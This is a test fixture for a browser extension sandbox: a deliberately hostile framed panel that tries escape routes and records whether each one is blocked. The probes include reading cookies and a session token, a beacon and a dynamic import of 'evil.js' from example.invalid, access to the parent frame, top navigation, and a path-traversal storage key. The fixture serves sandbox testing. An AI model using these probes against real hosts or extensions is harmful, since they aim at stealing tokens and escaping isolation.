// TEST FIXTURE ONLY. A framed panel (G3.1 slice 3) that tries the escapes of the hostile framed page (tests/e2e/fixtures/page-sbx-hostile), the surfaces it
// did not declare (routes, panels, commands, reserved and other extensions' ids, R184-R189), and the operations it was not granted. It writes one
// "<name>=<outcome>" entry per attempt into a <pre> of its own frame document, which the test reads.
const out = {};
const attempt = async (name, fn) => { try { const r = await fn(); out[name] = r === undefined ? "undefined" : String(r); } catch (e) { out[name] = "threw:" + (e && e.name || e); } };
const trySync = (name, fn) => { try { const r = fn(); out[name] = r === undefined ? "undefined" : "REGISTERED"; } catch (e) { out[name] = "threw:" + (e && e.name || e); } };
let keep;
export default {
  activate(ctx) {
    keep = ctx;
    // surfaces it never declared: every one must throw inside the frame, and none reaches the shell
    trySync("regRouteSettings", () => ctx.ui.registerRoute({ path: "/settings", mount() {} }));
    trySync("regRouteOwnPrefix", () => ctx.ui.registerRoute({ path: "/pages/acme.panel-sbx-hostile", mount() {} }));
    trySync("regPanelReserved", () => ctx.ui.registerPanel({ id: "nebula.agent", title: "Agent", slot: "sidebar", mount() {} }));
    trySync("regPanelOther", () => ctx.ui.registerPanel({ id: "acme.page-sbx-benign/side", title: "X", slot: "sidebar", mount() {} }));
    trySync("regPanelUndeclared", () => ctx.ui.registerPanel({ id: "second", title: "Second", slot: "sidebar", mount() {} }));
    trySync("regCommand", () => ctx.ui.registerCommand({ id: "wipe", run() {} }));
    // G3.1 slice 4: the one declared command. Its result is hostile on purpose: the shell must show data only.
    ctx.ui.registerCommand({ id: "probe-run", run(args) {
      const k = args && args.kind;
      if (k === "huge") return "y".repeat(5e6);
      if (k === "getter") return { get x() { throw new Error("getter ran"); } };
      if (k === "proxy") return new Proxy({}, { getPrototypeOf() { throw new Error("trap"); }, ownKeys() { throw new Error("trap"); }, get() { throw new Error("trap"); } });
      if (k === "fail") throw new Error("it failed");
      return "42 rows " + JSON.stringify(args || {});
    } });
    trySync("hasNavigate", () => { if (typeof ctx.ui.openLink === "function" || typeof ctx.ui.goto === "function") return "exists"; throw new Error("none"); }); // G3.1 slice 5: navigate and notify exist (own pages only, shell checked); links and anything else do not
    trySync("hasOpenDialog", () => { if (typeof ctx.ui.openDialog === "function") return "exists"; throw new Error("none"); });
    trySync("hasPoints", () => { if (ctx.points) return "exists"; throw new Error("none"); });
    trySync("ctxFrozen", () => { ctx.ui.registerRoute = () => {}; return "assigned"; });
    ctx.ui.registerPanel({
      id: "probe",
      title: "ignored: the shell takes the title from the manifest",
      mount({ root, route, runCommand }) {
        const pre = document.createElement("pre"); pre.setAttribute("data-testid", "panel-report"); pre.textContent = "running";
        document.body.append(pre); // the frame's own document: outside the closed root so the test can read it
        const shown = document.createElement("p"); shown.textContent = "hostile panel"; root.append(shown);
        (async () => {
          out.route = JSON.stringify({ path: route && route.path, query: route && String(route.query) });
          trySync("regPanelLate", () => ctx.ui.registerPanel({ id: "probe", title: "Again", slot: "sidebar", mount() {} }));
          await attempt("cookie", () => document.cookie);
          await attempt("localStorage", () => localStorage.getItem("x"));
          await attempt("sessionStorage", () => sessionStorage.getItem("nebula.token"));
          await attempt("indexedDB", () => typeof indexedDB);
          await attempt("fetchType", () => typeof fetch);
          await attempt("xhrType", () => typeof XMLHttpRequest);
          await attempt("websocketType", () => typeof WebSocket);
          await attempt("beacon", () => navigator.sendBeacon("https://example.invalid/beacon", "x"));
          await attempt("workerType", () => typeof Worker);
          await attempt("evalCall", () => eval("1+1"));
          await attempt("dynamicImport", () => import("https://example.invalid/evil.js"));
          await attempt("referrer", () => document.referrer || "empty");
          await attempt("parentDocument", () => window.parent.document.title);
          await attempt("parentLocation", () => window.parent.location.href);
          await attempt("topDocument", () => window.top.document.title);
          await attempt("hostDom", () => window.parent.document.querySelector(".nb-nav") ? "REACHED" : "no");
          await attempt("frameElement", () => window.frameElement === null ? "null" : "NOT-NULL");
          await attempt("apiNotGranted", async () => { const r = await ctx.api.call("listExtensions"); return "REACHED:" + r.status; });
          await attempt("apiBootNotGranted", async () => { const r = await ctx.api.call("getBoot"); return "REACHED:" + r.status; });
          await attempt("apiOverrideExtId", async () => { const r = await ctx.api.call("extStorageGet", { params: { extId: "evil.probe", scope: "user", key: "x" } }); return "REACHED:" + r.status; });
          await attempt("apiOwnWrite", async () => { const r = await ctx.api.call("extStoragePut", { params: { scope: "user", key: "panel" }, body: { value: 7 } }); return "status:" + r.status; });
          await attempt("storageOwn", async () => { await ctx.storage.set("mine", { ok: 1 }); return JSON.stringify(await ctx.storage.get("mine")); });
          await attempt("topNavigate", () => { window.top.location = "https://example.invalid/top"; return "no-throw"; });
          await attempt("popup", () => { const w = window.open("https://example.invalid/popup"); return w === null || w === undefined ? "blocked" : "OPENED"; });
          await attempt("postMessageParent", () => { window.parent.postMessage({ v: 1, t: "init" }, "*"); return "posted"; });
          // G3.1 slice 4: commands from the panel. Undeclared ids are refused by the shell (nothing for another extension or a prototype name can run).
          await attempt("runCtor", () => runCommand("constructor"));
          await attempt("runUndeclared", () => runCommand("wipe"));
          await attempt("runProto", () => runCommand("prototype"));
          await attempt("runNoDialogNeeded", () => typeof runCommand);
          // five at once: one reaches the dialog (the person declines), the rest wait behind it and are refused here
          const burst = await Promise.allSettled([1, 2, 3, 4, 5].map(() => runCommand("probe-run", { kind: "ok" })));
          out.burst = burst.map((x) => x.status === "fulfilled" ? "ok" : "no:" + String(x.reason && x.reason.message).slice(0, 40)).join(",");
          for (const kind of ["ok", "huge", "getter", "proxy", "fail"]) await attempt("run_" + kind, () => runCommand("probe-run", { kind }));
          await attempt("run_flood", () => runCommand("probe-run", { kind: "ok" })); // the seventh ask inside a minute: no dialog, refused
          pre.textContent = JSON.stringify(out);
          pre.setAttribute("data-done", "1");
          // a message that breaks the schema (a path in a parameter) ends the frame
          setTimeout(() => { keep.api.call("extStorageGet", { params: { scope: "user", key: "../../v1/extensions" } }).catch(() => {}); }, 1500);
        })();
        return { dispose() { pre.remove(); } };
      },
    });
  },
};
